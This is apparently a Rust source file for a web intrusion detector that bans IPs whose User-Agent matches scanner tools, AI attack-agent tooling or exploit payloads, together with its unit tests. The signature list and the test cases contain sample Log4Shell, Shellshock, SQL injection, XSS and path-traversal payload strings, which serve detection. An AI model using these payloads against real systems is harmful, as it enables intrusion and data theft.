use std::collections::HashMap;
use std::net::IpAddr;
use std::sync::Mutex;
use std::time::Duration;

use chrono::{DateTime, Utc};
use ipnet::IpNet;


use crate::detector::Detector;
use crate::detectors::netkey::{source_key, DEFAULT_IPV6_PREFIX};
use crate::detectors::agent_marks::{agent_user_agent, default_agent_signatures, is_truncated_browser_ua};
use crate::models::{Action, DetectionSignal, EventType, NormalizedEvent};

/// Default scanner user-agent substrings (case-insensitive matching).
///
/// Tool names, plus exploit payloads that attackers put *into* the
/// User-Agent header (Log4Shell `jndi:`, Shellshock `() {`, traversal to
/// system files, time-based SQLi `sleep(`, reflected XSS `<script`) — none of
/// them occurs in a real browser or crawler UA.
pub fn default_scanner_signatures() -> Vec<String> {
    [
        "nikto",
        "sqlmap",
        "nuclei",
        "nessus",
        "openvas",
        "w3af",
        "skipfish",
        "wpscan",
        "dirbuster",
        "gobuster",
        "masscan",
        "zgrab",
        // 2026-10 production review
        "wp2shell",
        "cve-20",
        "l9scan",
        "l9explore",
        "infrawatch",
        "pbx-scanner",
        "censysinspect",
        "odin-scanner",
        "modatscanner",
        // 2026-10-22 review: misspelt UA of a slow webshell checker
        // ("Mozlila/5.0 (Linux; Android 7.0; … Bulid/NRD90M; wv)", 40 IPs).
        "mozlila",
        // 2026-12: ARTEX LLM attack-agent framework (FBI IC3 PSA 2026-12-05
        // and vendor reports). The tool names are listed one by one instead
        // of a generic `artex-` / `artex/`: as substrings those also hit
        // unrelated products whose names end in "artex" (`Cartex-…`,
        // `Smartex/…`). ` artex` (leading space) covers `Mozilla/5.0 ARTeX`
        // without matching such words. `norma/0.` is the framework's fetch
        // tool (`norma/0.4`).
        "artex-auth-pentest",
        "artex-enrich",
        "artex-pentest",
        "artex-worker",
        " artex",
        "norma/0.",
        "spa-api-recon",
        // payloads carried in the UA itself
        "jndi:",
        "/etc/passwd",
        "win.ini",
        "boot.ini",
        "() {",
        "sleep(",
        "<script",
    ]
    .iter()
    .map(|s| s.to_string())
    .collect()
}

/// HTTP scanner fingerprint detector.
///
/// Checks the `user_agent` metadata field against a list of known scanner
/// signatures using case-insensitive substring matching. A single match
/// immediately produces a detection signal.
pub struct ScannerFingerprintDetector {
    /// Signatures as configured (used in the signal reason).
    scanners: Vec<String>,
    /// Lower-cased signatures, same order as `scanners`.
    scanners_lc: Vec<String>,
    ban_duration: Duration,
    /// IPv6 ban prefix (default /64; 0/128 = per address).
    ipv6_prefix: u8,
    /// Built-in marks of agentic attack tooling
    /// ([`crate::detectors::agent_marks`]), lower-cased; empty = off. Applied
    /// on top of `scanners`, whatever the host configured there.
    agent_signatures_lc: Vec<String>,
    /// Sources that drew the scored truncated-User-Agent signal, with the
    /// time of it: the signal is sent once per quiet period, because the
    /// scoring engine adds up every signal it is given.
    truncated_scored: Mutex<HashMap<IpNet, DateTime<Utc>>>,
}

impl ScannerFingerprintDetector {
    pub fn new() -> Self {
        Self::with_config(default_scanner_signatures(), Duration::from_secs(259200)) // 72h
    }

    pub fn with_config(scanners: Vec<String>, ban_duration: Duration) -> Self {
        // Empty signatures would match every UA: drop them.
        let scanners: Vec<String> = scanners.into_iter().filter(|s| !s.trim().is_empty()).collect();
        let scanners_lc = scanners.iter().map(|s| s.to_lowercase()).collect();
        Self {
            scanners,
            scanners_lc,
            ban_duration,
            ipv6_prefix: DEFAULT_IPV6_PREFIX,
            agent_signatures_lc: default_agent_signatures(),
            truncated_scored: Mutex::new(HashMap::new()),
        }
    }

    /// True when `key` has not drawn the scored truncated-User-Agent signal
    /// within the quiet period (and records `ts` as its time).
    fn truncated_due(&self, key: IpNet, ts: DateTime<Utc>) -> bool {
        let quiet = chrono::Duration::seconds(TRUNCATED_UA_QUIET_SECS);
        let mut seen = self.truncated_scored.lock().unwrap_or_else(|e| e.into_inner());
        if seen.get(&key).is_some_and(|last| ts < *last + quiet) {
            return false;
        }
        if seen.len() >= TRUNCATED_UA_MAX_TRACKED {
            seen.retain(|_, last| ts < *last + quiet);
            if seen.len() >= TRUNCATED_UA_MAX_TRACKED {
                // A flood of such clients. Forgetting the ones already scored
                // would let each draw a second signal and be banned by this
                // weak mark alone, so new ones go unscored until there is room.
                return false;
            }
        }
        seen.insert(key, ts);
        true
    }

    /// Built-in agent-tooling marks on (the default) or off.
    pub fn with_agent_signatures(mut self, on: bool) -> Self {
        self.agent_signatures_lc = if on { default_agent_signatures() } else { Vec::new() };
        self
    }

    /// Ban IPv6 sources as this prefix (0 or 128 = per address).
    pub fn with_ipv6_prefix(mut self, prefix: u8) -> Self {
        self.ipv6_prefix = prefix;
        self
    }

    fn compute_evidence_hash(ip: &IpAddr, ua: &str) -> [u8; 32] {
        let input = format!("{ip}:scanner_fingerprint:{ua}");
        *blake3::hash(input.as_bytes()).as_bytes()
    }

    /// Check if user_agent matches any known scanner signature (case-insensitive).
    fn matches_scanner(&self, user_agent: &str) -> Option<String> {
        let ua_lower = user_agent.to_lowercase();
        if let Some(i) = self.scanners_lc.iter().position(|sig| ua_lower.contains(sig.as_str())) {
            return Some(self.scanners[i].clone());
        }
        if self.agent_signatures_lc.is_empty() {
            return None;
        }
        self.agent_signatures_lc
            .iter()
            .find(|sig| ua_lower.contains(sig.as_str()))
            .cloned()
            .or_else(|| agent_user_agent(ua_lower.trim()))
    }
}

/// A truncated browser User-Agent scores 100 × 0.8 = 80 points: under the
/// default ban threshold alone, over it with one reconnaissance hit.
const TRUNCATED_UA_SEVERITY: u8 = 100;
const TRUNCATED_UA_CONFIDENCE: f32 = 0.8;
/// One scored signal per source in this many seconds. Longer than the
/// scoring window (20-30 min on every host, its cutoff inclusive), so two of
/// them never add up to a ban by themselves.
const TRUNCATED_UA_QUIET_SECS: i64 = 2100;
/// Sources remembered for the quiet period.
const TRUNCATED_UA_MAX_TRACKED: usize = 20_000;

impl Default for ScannerFingerprintDetector {
    fn default() -> Self {
        Self::new()
    }
}

impl Detector for ScannerFingerprintDetector {
    fn name(&self) -> &str {
        "scanner_fingerprint"
    }

    fn process(&self, event: &NormalizedEvent) -> Option<DetectionSignal> {
        match event.event_type {
            EventType::HttpRequest | EventType::Http4xx | EventType::Http5xx => {}
            _ => return None,
        }

        let user_agent = event.metadata.get("user_agent")?;
        let ip = event.source_ip;
        let Some(matched) = self.matches_scanner(user_agent) else {
            // A browser string cut off after the engine token: nearly always a
            // scanner, now and then a desktop app fetching one page. Scored
            // below the ban threshold, so it bans with any other evidence.
            if self.agent_signatures_lc.is_empty()
                || !is_truncated_browser_ua(user_agent.trim().to_ascii_lowercase().as_str())
            {
                return None;
            }
            let key = source_key(ip, self.ipv6_prefix);
            if !self.truncated_due(key, event.timestamp) {
                return None;
            }
            return Some(DetectionSignal {
                source_ip: key,
                severity: TRUNCATED_UA_SEVERITY,
                confidence: TRUNCATED_UA_CONFIDENCE,
                reason: format!("Scanner fingerprint: truncated browser user-agent from {ip} (scored)"),
                evidence_hash: Self::compute_evidence_hash(&ip, user_agent),
                suggested_action: Action::Ban(self.ban_duration),
                detector_name: self.name().to_string(),
                timestamp: event.timestamp,
            });
        };

        let reason = format!(
            "Scanner fingerprint: user-agent matches '{}' from {}",
            matched, ip
        );
        let evidence_hash = Self::compute_evidence_hash(&ip, user_agent);

        Some(DetectionSignal {
            source_ip: source_key(ip, self.ipv6_prefix),
            severity: 200,
            confidence: 0.85,
            reason,
            evidence_hash,
            suggested_action: Action::Ban(self.ban_duration),
            detector_name: self.name().to_string(),
            timestamp: event.timestamp,
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use chrono::Utc;
    use std::collections::HashMap;

    fn make_http_event_with_ua(ip: &str, ua: &str, event_type: EventType) -> NormalizedEvent {
        let mut metadata = HashMap::new();
        metadata.insert("path".to_string(), "/test".to_string());
        metadata.insert("method".to_string(), "GET".to_string());
        metadata.insert("user_agent".to_string(), ua.to_string());
        metadata.insert("status_code".to_string(), "200".to_string());
        NormalizedEvent {
            timestamp: Utc::now(),
            source_ip: ip.parse().unwrap(),
            event_type,
            source_name: "nginx".to_string(),
            raw_line: format!("GET /test - {ua}"),
            metadata,
        }
    }

    #[test]
    fn nikto_triggers_ban() {
        let mut det = ScannerFingerprintDetector::new();
        let event = make_http_event_with_ua(
            "1.2.3.4",
            "Mozilla/5.0 (Nikto/2.1.5)",
            EventType::HttpRequest,
        );
        let signal = det.process(&event).expect("should detect Nikto");
        assert_eq!(signal.severity, 200);
        assert_eq!(signal.confidence, 0.85);
        assert_eq!(
            signal.suggested_action,
            Action::Ban(Duration::from_secs(259200))
        );
        assert!(signal.reason.contains("nikto"));
        assert_eq!(signal.detector_name, "scanner_fingerprint");
    }

    #[test]
    fn sqlmap_triggers_ban() {
        let mut det = ScannerFingerprintDetector::new();
        let event = make_http_event_with_ua(
            "5.6.7.8",
            "sqlmap/1.6.2#stable",
            EventType::Http4xx,
        );
        assert!(det.process(&event).is_some());
    }

    #[test]
    fn nuclei_triggers_ban() {
        let mut det = ScannerFingerprintDetector::new();
        let event = make_http_event_with_ua(
            "5.6.7.8",
            "Nuclei - Open-source project",
            EventType::HttpRequest,
        );
        assert!(det.process(&event).is_some());
    }

    #[test]
    fn wpscan_triggers_ban() {
        let mut det = ScannerFingerprintDetector::new();
        let event = make_http_event_with_ua(
            "5.6.7.8",
            "WPScan v3.8.24",
            EventType::HttpRequest,
        );
        assert!(det.process(&event).is_some());
    }

    #[test]
    fn gobuster_triggers_ban() {
        let mut det = ScannerFingerprintDetector::new();
        let event = make_http_event_with_ua(
            "5.6.7.8",
            "gobuster/3.6",
            EventType::Http4xx,
        );
        assert!(det.process(&event).is_some());
    }

    #[test]
    fn mozilla_no_trigger() {
        let mut det = ScannerFingerprintDetector::new();
        let event = make_http_event_with_ua(
            "1.2.3.4",
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36",
            EventType::HttpRequest,
        );
        assert!(det.process(&event).is_none());
    }

    #[test]
    fn chrome_no_trigger() {
        let mut det = ScannerFingerprintDetector::new();
        let event = make_http_event_with_ua(
            "1.2.3.4",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0",
            EventType::HttpRequest,
        );
        assert!(det.process(&event).is_none());
    }

    #[test]
    fn case_insensitive_match() {
        let mut det = ScannerFingerprintDetector::new();
        let event = make_http_event_with_ua(
            "1.2.3.4",
            "NIKTO/2.1.5",
            EventType::HttpRequest,
        );
        assert!(det.process(&event).is_some(), "should match case-insensitively");
    }

    #[test]
    fn mixed_case_match() {
        let mut det = ScannerFingerprintDetector::new();
        let event = make_http_event_with_ua(
            "1.2.3.4",
            "Sqlmap v1.0",
            EventType::HttpRequest,
        );
        assert!(det.process(&event).is_some());
    }

    #[test]
    fn auth_failure_event_ignored() {
        let mut det = ScannerFingerprintDetector::new();
        let mut metadata = HashMap::new();
        metadata.insert("user_agent".to_string(), "nikto/2.0".to_string());
        let event = NormalizedEvent {
            timestamp: Utc::now(),
            source_ip: "1.2.3.4".parse().unwrap(),
            event_type: EventType::AuthFailure,
            source_name: "ssh".to_string(),
            raw_line: "test".to_string(),
            metadata,
        };
        assert!(det.process(&event).is_none());
    }

    #[test]
    fn smtp_event_ignored() {
        let mut det = ScannerFingerprintDetector::new();
        let mut metadata = HashMap::new();
        metadata.insert("user_agent".to_string(), "nikto/2.0".to_string());
        let event = NormalizedEvent {
            timestamp: Utc::now(),
            source_ip: "1.2.3.4".parse().unwrap(),
            event_type: EventType::SmtpAuthFailure,
            source_name: "postfix".to_string(),
            raw_line: "test".to_string(),
            metadata,
        };
        assert!(det.process(&event).is_none());
    }

    #[test]
    fn missing_user_agent_no_signal() {
        let mut det = ScannerFingerprintDetector::new();
        let event = NormalizedEvent {
            timestamp: Utc::now(),
            source_ip: "1.2.3.4".parse().unwrap(),
            event_type: EventType::HttpRequest,
            source_name: "nginx".to_string(),
            raw_line: "GET /".to_string(),
            metadata: HashMap::new(),
        };
        assert!(det.process(&event).is_none());
    }

    #[test]
    fn http5xx_also_checked() {
        let mut det = ScannerFingerprintDetector::new();
        let event = make_http_event_with_ua(
            "1.2.3.4",
            "nikto/2.1.5",
            EventType::Http5xx,
        );
        assert!(det.process(&event).is_some());
    }

    #[test]
    fn custom_scanner_list() {
        let mut det = ScannerFingerprintDetector::with_config(
            vec!["mybot".into(), "evilcrawler".into()],
            Duration::from_secs(7200),
        );

        let event1 = make_http_event_with_ua("1.2.3.4", "MyBot/1.0", EventType::HttpRequest);
        let signal = det.process(&event1).expect("custom scanner should match");
        assert_eq!(
            signal.suggested_action,
            Action::Ban(Duration::from_secs(7200))
        );

        // Default scanner should NOT match custom list
        let event2 = make_http_event_with_ua("1.2.3.4", "nikto/2.0", EventType::HttpRequest);
        assert!(det.process(&event2).is_none());
    }

    #[test]
    fn ipv6_scanner() {
        let mut det = ScannerFingerprintDetector::new();
        let event = make_http_event_with_ua(
            "2001:db8::dead:beef",
            "sqlmap/1.6",
            EventType::HttpRequest,
        );
        let signal = det.process(&event).expect("IPv6 should trigger");
        assert!(signal.source_ip.addr().to_string().contains("2001:db8"));
    }

    #[test]
    fn multiple_scans_same_ip() {
        let mut det = ScannerFingerprintDetector::new();
        let event1 = make_http_event_with_ua("1.2.3.4", "nikto/2.0", EventType::HttpRequest);
        assert!(det.process(&event1).is_some());

        let event2 = make_http_event_with_ua("1.2.3.4", "sqlmap/1.6", EventType::HttpRequest);
        assert!(det.process(&event2).is_some());
    }

    #[test]
    fn evidence_hash_differs_for_different_uas() {
        let mut det = ScannerFingerprintDetector::new();
        let event1 = make_http_event_with_ua("1.2.3.4", "nikto/2.0", EventType::HttpRequest);
        let s1 = det.process(&event1).unwrap();

        let event2 = make_http_event_with_ua("1.2.3.4", "sqlmap/1.6", EventType::HttpRequest);
        let s2 = det.process(&event2).unwrap();

        assert_ne!(s1.evidence_hash, s2.evidence_hash);
    }

    #[test]
    fn default_constructor() {
        let det = ScannerFingerprintDetector::default();
        assert_eq!(det.name(), "scanner_fingerprint");
        assert_eq!(det.scanners.len(), default_scanner_signatures().len());
        assert!(det.scanners.len() >= 28);
        assert_eq!(det.ban_duration, Duration::from_secs(259200));
    }

    #[test]
    fn all_default_scanners_match() {
        let mut det = ScannerFingerprintDetector::new();
        let scanners = vec![
            "nikto", "sqlmap", "nuclei", "nessus", "openvas", "w3af",
            "skipfish", "wpscan", "dirbuster", "gobuster", "masscan", "zgrab",
        ];
        for scanner in scanners {
            let event = make_http_event_with_ua(
                "1.2.3.4",
                &format!("{scanner}/1.0"),
                EventType::HttpRequest,
            );
            assert!(
                det.process(&event).is_some(),
                "scanner '{}' should trigger",
                scanner
            );
        }
    }

    #[test]
    fn new_signatures_and_payloads_match_case_insensitively() {
        let det = ScannerFingerprintDetector::new();
        for ua in [
            "WP2Shell/1.0",
            "Mozilla/5.0 (CVE-2025-1234 checker)",
            "Mozilla/5.0 (l9scan/2.0.; +https://leakix.net)",
            "l9explore/1.2.2",
            "InfraWatch scanner",
            "PBX-Scanner",
            "Mozilla/5.0 CensysInspect/1.1",
            "odin-scanner/1.0",
            "ModatScanner/1.0",
            "Mozlila/5.0 (Linux; Android 7.0; SM-G892A Bulid/NRD90M; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/60.0.3112.107 Mobile Safari/537.36",
            "${jndi:ldap://x.example/a}",
            "() { :; }; /bin/bash -c id",
            "Mozilla/5.0' AND SLEEP(5)--",
            "<script>alert(1)</script>",
            "../../../../etc/passwd",
            "..\\..\\windows\\win.ini",
            "C:/boot.ini",
        ] {
            let ev = make_http_event_with_ua("100.64.0.3", ua, EventType::HttpRequest);
            assert!(det.process(&ev).is_some(), "UA {ua:?} must match");
        }
    }

    #[test]
    fn common_browsers_and_crawlers_do_not_match() {
        let det = ScannerFingerprintDetector::new();
        for ua in [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36",
            "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1",
            "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
            "Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)",
            "Mozilla/5.0 (X11; Linux x86_64; rv:131.0) Gecko/20100101 Firefox/131.0",
            "-",
        ] {
            let ev = make_http_event_with_ua("100.64.0.3", ua, EventType::HttpRequest);
            assert!(det.process(&ev).is_none(), "UA {ua:?} must not match");
        }
    }

    #[test]
    fn artex_agent_user_agents_match() {
        let det = ScannerFingerprintDetector::new();
        for ua in [
            "artex-auth-pentest",
            "artex-enrich/1.0",
            "artex-pentest/1.0",
            "ARTEX-worker/1.0",
            "Mozilla/5.0 ARTeX",
            "norma/0.4",
            "Mozilla/5.0 (spa-api-recon spider)",
        ] {
            let ev = make_http_event_with_ua("100.64.0.4", ua, EventType::HttpRequest);
            assert!(det.process(&ev).is_some(), "UA {ua:?} must match");
        }
    }

    #[test]
    fn artex_patterns_do_not_hit_browsers_or_similar_words() {
        let det = ScannerFingerprintDetector::new();
        for ua in [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Cartex/2.4",
            "Cartex-Sync/3.1 (Linux)",
            "Mozilla/5.0 (Linux; Android 14) Smartex/1.0 Mobile",
            "Smartex-Client/5.2",
            "SmartexWorker/1.0",
            "Mozilla/5.0 (compatible; Normal/1.0)",
        ] {
            let ev = make_http_event_with_ua("100.64.0.4", ua, EventType::HttpRequest);
            assert!(det.process(&ev).is_none(), "UA {ua:?} must not match");
        }
    }

    #[test]
    fn empty_signature_is_ignored_and_ipv6_uses_prefix() {
        let det = ScannerFingerprintDetector::with_config(vec!["".into(), "  ".into()], Duration::from_secs(60));
        let ev = make_http_event_with_ua("100.64.0.3", "anything", EventType::HttpRequest);
        assert!(det.process(&ev).is_none());

        let det = ScannerFingerprintDetector::new();
        let ev = make_http_event_with_ua("2001:db8:9:9::1", "sqlmap/1.8", EventType::HttpRequest);
        assert_eq!(det.process(&ev).unwrap().source_ip.to_string(), "2001:db8:9:9::/64");
    }

    #[test]
    fn agent_marks_apply_even_when_the_host_overrides_scanners() {
        let mut det = ScannerFingerprintDetector::with_config(
            vec!["nikto".into()],
            Duration::from_secs(3600),
        );
        for ua in [
            "Mozilla/5.0 (artex-recon)",
            "ARTEX-Assessment/1.0 (engagement=acme)",
            "artex-canary-k3j2h1g0",
            "Mozilla/5.0 (compatible; artx-census)",
            "Fuzz Faster U Fool v2.3.0",
            "norma/0.4",
            "recon/1.0",
            "ScopeWeaver/2.1",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        ] {
            let ev = make_http_event_with_ua("100.64.0.9", ua, EventType::HttpRequest);
            assert!(det.process(&ev).is_some(), "{ua}");
        }
        for ua in [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36",
            "Mozilla/5.0 (compatible; Smartex-Crawler/2.0)",
            "Cartex/1.0",
            "curl/8.7.1",
        ] {
            let ev = make_http_event_with_ua("100.64.0.9", ua, EventType::HttpRequest);
            assert!(det.process(&ev).is_none(), "{ua}");
        }
    }

    #[test]
    fn a_truncated_browser_user_agent_is_scored_not_banned() {
        let points = |s: &DetectionSignal| s.severity as f32 * s.confidence;
        for (i, ua) in [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15",
        ]
        .iter()
        .enumerate()
        {
            let det = ScannerFingerprintDetector::new();
            let ev = make_http_event_with_ua(&format!("100.64.0.{}", 8 + i), ua, EventType::HttpRequest);
            let s = det.process(&ev).expect("scored");
            assert!(points(&s) < 100.0 && points(&s) >= 64.0, "{ua}: {}", points(&s));
            assert!(s.reason.contains("truncated"), "{}", s.reason);
        }
        // A named mark still bans on sight.
        let det = ScannerFingerprintDetector::new();
        let ev = make_http_event_with_ua("100.64.0.8", "Mozilla/5.0 (artex-recon)", EventType::HttpRequest);
        assert!(points(&det.process(&ev).unwrap()) >= 100.0);
        // Off with the marks.
        let off = ScannerFingerprintDetector::new().with_agent_signatures(false);
        let ev = make_http_event_with_ua(
            "100.64.0.8",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
            EventType::HttpRequest,
        );
        assert!(off.process(&ev).is_none());
    }

    #[test]
    fn the_truncated_user_agent_signal_is_sent_once_per_scoring_window() {
        // The scoring engine adds up every signal: a visitor loading three
        // pages must not collect three of them.
        let det = ScannerFingerprintDetector::new();
        let ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36";
        let at = |ip: &str, secs: i64| {
            let mut ev = make_http_event_with_ua(ip, ua, EventType::HttpRequest);
            ev.timestamp = chrono::DateTime::from_timestamp(1_800_000_000 + secs, 0).unwrap();
            ev
        };
        assert!(det.process(&at("100.64.0.20", 0)).is_some());
        for secs in [1, 60, 900, 1800, TRUNCATED_UA_QUIET_SECS - 1] {
            assert!(det.process(&at("100.64.0.20", secs)).is_none(), "{secs}");
        }
        // Another source is its own count; the first one is due again later.
        assert!(det.process(&at("100.64.0.21", 5)).is_some());
        assert!(det.process(&at("100.64.0.20", TRUNCATED_UA_QUIET_SECS)).is_some());
        assert!(det.process(&at("100.64.0.20", TRUNCATED_UA_QUIET_SECS + 1)).is_none());
        // IPv6: one count for the /64 the signal is about.
        assert!(det.process(&at("2001:db8:1:2::1", 0)).is_some());
        assert!(det.process(&at("2001:db8:1:2::2", 1)).is_none());
        // Memory is bounded, and a flood of such clients cannot make an
        // earlier one draw a second signal inside the quiet period.
        let det = ScannerFingerprintDetector::new();
        assert!(det.process(&at("100.127.0.1", 0)).is_some());
        for i in 0..(TRUNCATED_UA_MAX_TRACKED as u32 + 50) {
            let ip = std::net::Ipv4Addr::from(0x6440_0000 + i).to_string();
            det.process(&at(&ip, 10));
        }
        assert!(det.truncated_scored.lock().unwrap().len() <= TRUNCATED_UA_MAX_TRACKED);
        assert!(det.process(&at("100.127.0.1", 600)).is_none());
        assert!(det.process(&at("100.127.0.1", TRUNCATED_UA_QUIET_SECS + 1)).is_some());
    }

    #[test]
    fn agent_marks_can_be_switched_off() {
        let mut det = ScannerFingerprintDetector::with_config(
            vec!["nikto".into()],
            Duration::from_secs(3600),
        )
        .with_agent_signatures(false);
        let ev = make_http_event_with_ua("100.64.0.9", "Mozilla/5.0 (artex-recon)", EventType::HttpRequest);
        assert!(det.process(&ev).is_none());
    }
}
